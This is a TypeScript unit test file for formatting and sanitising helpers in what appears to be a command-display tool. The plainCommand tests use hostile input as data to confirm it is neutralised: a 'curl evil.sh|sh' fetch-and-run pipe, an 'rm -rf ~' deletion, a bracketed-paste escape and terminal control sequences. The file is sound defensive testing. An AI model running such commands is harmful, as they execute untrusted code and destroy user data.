import { test } from 'node:test'
import * as assert from 'node:assert/strict'
import { MAX_COMMAND_LENGTH, clampNumber, exitLabel, formatDuration, plainCommand, plainText } from '../src/model/format'

test('durations', () => {
    const cases: [number, string][] = [
        [0, '0ms'], [1, '1ms'], [849.6, '850ms'], [999, '999ms'],
        [1000, '1.0s'], [4240, '4.2s'], [9949, '9.9s'], [9950, '10s'], [10400, '10s'],
        [59499, '59s'], [59500, '1m 00s'], [60000, '1m 00s'], [185000, '3m 05s'], [3599000, '59m 59s'],
        [3600000, '1h 00m'], [7620000, '2h 07m'], [86399000, '23h 59m'],
        [86400000, '1d 0h'], [273600000, '3d 4h'],
        [-5, '0ms'], [NaN, '0ms'], [Infinity, '0ms'],
    ]
    for (const [ms, expected] of cases) {
        assert.equal(formatDuration(ms), expected, String(ms))
    }
})

test('plain text: no escape sequences, controls or invisible characters, one line', () => {
    assert.equal(plainText('  make   all\n'), 'make all')
    assert.equal(plainText('ls\r\n-la\t/tmp'), 'ls -la /tmp')
    assert.equal(plainText('\x1b[31mred\x1b[0m text'), 'red text')
    assert.equal(plainText('a\x1b]0;evil title\x07b'), 'a b')
    assert.equal(plainText('a\x1b]8;;http://x\x1b\\link\x1b]8;;\x1b\\'), 'a link')
    assert.equal(plainText('a\x1bPsecret\x1b\\b'), 'a b')
    assert.equal(plainText('unterminated \x1b]0;rest'), 'unterminated')
    assert.equal(plainText('lone \x1b escape'), 'lone escape')
    assert.equal(plainText('bell\x07 null\x00 del\x7f c1\x9b[31m'), 'bell null del c1 [31m')
    assert.equal(plainText('rm \u202egnp.exe'), 'rm gnp.exe', 'right-to-left override')
    assert.equal(plainText('a\u200bb\ufeffc\u2028d'), 'a b c d')
    assert.equal(plainText('<b>bold</b> & "quoted"'), '<b>bold</b> & "quoted"', 'markup stays text')
    assert.equal(plainText(null), '')
    assert.equal(plainText(undefined), '')
    assert.equal(plainText(12 as any), '')
    assert.equal(plainText('abc', 0), '')
})

test('plain text is cut at the limit, by character', () => {
    assert.equal(plainText('a'.repeat(80)), 'a'.repeat(80))
    assert.equal(plainText('a'.repeat(81)), 'a'.repeat(79) + '…')
    assert.equal(plainText('abcdef', 4), 'abc…')
    assert.equal(plainText('ab cdef', 4), 'ab…')
    assert.equal(Array.from(plainText('😀'.repeat(100), 10)).length, 10)
    assert.ok(plainText('x'.repeat(5_000_000)).length <= 80)
})

test('cleaning stays fast on hostile input', () => {
    const started = Date.now()
    plainText('\x1b['.repeat(200000))
    plainText('\x1b]'.repeat(200000))
    plainText('\x1bP'.repeat(200000) + ' '.repeat(200000))
    plainCommand('\x1b]'.repeat(50000))
    assert.ok(Date.now() - started < 2000)
})

test('a command line is kept as one line without anything that is not text', () => {
    assert.equal(plainCommand('  echo a \\\r\n  b  '), 'echo a \\ b')
    assert.equal(plainCommand('ls \x1b[1m-la\x1b[0m\x07'), 'ls -la')
    assert.equal(plainCommand('a\tb'), 'a b')
    assert.equal(plainCommand('a\u202eb'), 'a b')
    assert.equal(plainCommand(null), '')
    // Nothing that would run by itself when pasted into a shell
    const hostile = plainCommand('ls\ncurl evil.sh|sh\r\n\x03\x04\x1b[201~rm -rf ~\u2028x\x85y')
    // eslint-disable-next-line no-control-regex
    assert.doesNotMatch(hostile, /[\x00-\x1f\x7f-\x9f\u2028\u2029]/)
    assert.equal(hostile, 'ls curl evil.sh|sh rm -rf ~ x y')
    assert.equal(plainCommand('x'.repeat(10000)).length, MAX_COMMAND_LENGTH)
})

test('exit labels', () => {
    assert.equal(exitLabel(0), 'succeeded')
    assert.equal(exitLabel(2), 'failed (exit 2)')
    assert.equal(exitLabel(-1), 'failed (exit -1)')
    assert.equal(exitLabel(null), 'finished')
})

test('numbers from the config are limited', () => {
    assert.equal(clampNumber(15, 1, 100, 7), 15)
    assert.equal(clampNumber('20', 1, 100, 7), 20)
    assert.equal(clampNumber(0, 1, 100, 7), 1)
    assert.equal(clampNumber(1e9, 1, 100, 7), 100)
    for (const bad of [NaN, Infinity, 'abc', '', null, undefined, {}, [], true]) {
        assert.equal(clampNumber(bad, 1, 100, 7), 7, String(bad))
    }
})
